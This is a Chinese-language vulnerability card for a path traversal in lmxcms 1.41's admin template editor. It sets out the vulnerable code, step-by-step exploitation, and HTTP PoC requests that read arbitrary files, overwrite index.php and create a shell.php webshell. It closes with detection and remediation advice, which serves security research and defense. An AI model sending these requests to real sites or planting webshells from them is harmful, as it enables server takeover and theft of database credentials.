---
id: web-php-rce-lmxcms-template-edit-dir-traversal-file-write
title: lmxcms 后台模板编辑 dir 路径穿越：file_put_contents 任意文件写入/新建 WebShell 与任意文件读取
type: scenario
domain: web
path: web/php/rce
technique: lmxcms-template-edit-dir-traversal-file-write
aliases:
- lmxcms 任意文件写入
- lmxcms 任意文件读取
- Template editfile
- dir=../../index.php
- file::put
- 模板编辑 getshell
- 后台模板写入
tags:
- php
- cms
- path-traversal
- arbitrary-file-write
- arbitrary-file-read
- file-put-contents
- template
- rce
- backend
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
affected_versions: lmxcms 1.41（原文审计版本；未给出修复版本/完整区间）
verification:
  verified_by: verifier-V827
  verified_at: '2026-11-15T19:27:41+08:00'
  notes: 已对照原文与截图核对：editfile 读取 file::getcon(config['template'].$dir)、写入 file::put(config['template'].$dir.'/'.filename, stripslashes(temcontent))（图38/43/44）；dir=default/../../index.php 读 index.php（图40）、覆盖 index.php 写 phpinfo（图42/46/47）、filename=shell.php 新建并访问执行（图48/49）均一致；openDir 后缀白名单只限制展示（图35）、template_edit 开关语义正确。按原文版本补设 lmxcms 1.41。dedup 候选 kitecms/cmseasy/ofcms 均 related/new（参数形态与新建文件能力不同）。未验证点：未复现。
---

## 一句话结论

lmxcms 后台模板管理 `editfile()` 把 `$_GET['dir']` 直接拼到模板根目录后用于 `file::getcon()` 读取和 `file::put()`（`file_put_contents`）写入，全程不校验 `../` 与扩展名：`dir=default/../../index.php` 可读取站点入口文件内容；提交 `dir=default/../../&filename=index.php&temcontent=<?php phpinfo();?>` 可覆盖入口文件，`filename=shell.php` 则新建 WebShell，访问后代码执行。

## 原理

- **路径拼接**：`editfile()` 先取 `$dir=$_GET['dir']`；读分支 `$content = file::getcon($this->config['template'].$dir)`，写分支 `file::put($this->config['template'].$dir.'/'.$_POST['filename'], stripslashes($_POST['temcontent']))`。`config['template']` 是模板目录前缀，`$dir` 与 `$filename` 都完全由请求控制，没有 `realpath`、没有 `../` 过滤、没有扩展名校验。
- **任意文件读取**：`dir=default/../../index.php` 使拼接路径归一化到站点根 `index.php`，页面把读取内容放进 `<textarea>` 回显，可直接读数据库配置等敏感文件。
- **任意文件写入/新建**：POST `settemcontent` 时进入写分支，`file_put_contents`（`file::put`）在目标不存在时会创建新文件；把 `dir` 设为 `default/../../`、`filename` 设为 `shell.php`，即可在 Web 根目录新建 PHP 文件。内容经 `stripslashes` 只去掉反斜杠，不影响 `<?php ... ?>`。
- **覆盖入口文件**：`filename=index.php`、`temcontent` 为原 index.php 内容加 `phpinfo();`，即可覆盖入口文件；访问首页时 PHP 执行。
- **模板编辑开关**：代码中 `if($this->config['template_edit']){ rewrite::js_back('系统设置禁止修改模板文件'); }` 仅在配置禁止时拦截；默认可编辑场景下直接可用。
- **目录列表白名单不影响写**：`openDir()` 只展示 `html/jpg/gif/png/bmp/css/js` 后缀文件，但 `editfile()` 的读写参数没有复用该白名单，可越过展示限制直接操作任意路径。

## 触发条件

- 已登录 lmxcms 后台（模板管理 → 查看模板文件 → 编辑）。
- 站点配置允许模板编辑（`template_edit` 未设为禁止），模板目录存在。
- Web 进程对目标文件/目录有读写权限；写入的 PHP 文件位于 Web 可解析目录。
- 文章审计版本 lmxcms 1.41（其它版本以实际代码为准）。

## 利用步骤

1. 登录后台，进入「模板管理 → 查看模板文件」，点击任意文件编辑，抓取 `admin.php?m=Template&a=editfile&dir=...` 请求。
2. 读取任意文件：改 `dir=default/../../index.php`（按目录深度调整 `../` 数量），响应 `<textarea>` 中出现站点入口文件内容。
3. 覆盖入口文件：POST `dir=default/../../`、`filename=index.php`、`temcontent=<原内容>+phpinfo();`、`settemcontent=提交`，返回「修改成功」后访问首页，phpinfo 执行。
4. 新建 WebShell：POST `dir=default/../../`、`filename=shell.php`、`temcontent=<?php phpinfo();?>`，返回成功后访问 `http://target/shell.php`。
5. 可将 `temcontent` 换成一句话木马或命令执行载荷，进一步控制服务器。

## PoC

```http
# 读取站点根 index.php
GET /admin.php?m=Template&a=editfile&dir=default/../../index.php HTTP/1.1
Cookie: PHPSESSID=<后台会话>

# 覆盖入口文件写入 phpinfo
POST /admin.php?m=Template&a=editfile&dir=default/../../ HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<后台会话>

temcontent=%3C%3Fphp+phpinfo()%3B%3F%3E&filename=index.php&settemcontent=%E6%8F%90%E4%BA%A4

# 新建 shell.php
POST /admin.php?m=Template&a=editfile&dir=default/../../ HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<后台会话>

temcontent=%3C%3Fphp+phpinfo()%3B%3F%3E&filename=shell.php&settemcontent=%E6%8F%90%E4%BA%A4
```

## 变体与关联

- 变体：`filename` 参数本身也可带 `../`，与 `dir` 组合可写任意路径；`temcontent` 可写任意 PHP 代码/木马。
- 变体：读分支可读取 `inc/config.inc.php` 等配置文件，获取数据库账号口令。
- 关联：[[web-php-rce-kitecms-template-fileedit-path-traversal-write-read]]（同类后台模板编辑穿越读写，但本卡可新建文件且读取参数为 dir）；[[web-php-rce-cmseasy-cve-2021-42643-template-save-file-write]]（后台模板保存写 shell）；[[web-php-rce-joomla-admin-template-editor-webshell]]（后台模板编辑器 getshell）。

## 检测与防御

- 修复：`dir`/`filename` 使用白名单（已安装模板名 + 已知文件名），拼接后 `realpath()` 校验必须位于模板目录内；禁止 `..`、绝对路径与任意扩展名；写文件限制为模板后缀。
- 配置：关闭后台模板编辑（`template_edit` 禁止）；Web 进程对站点根目录与程序文件不可写。
- 检测：模板编辑请求的 `dir`/`filename` 出现 `../`、`.php`、绝对路径；模板目录外文件被修改；Web 根出现新增 PHP 文件；`file_put_contents` 写入内容的审计日志。
- 加固：后台启用二次认证、限制来源 IP、操作审计；文件完整性监控覆盖入口文件与配置目录。
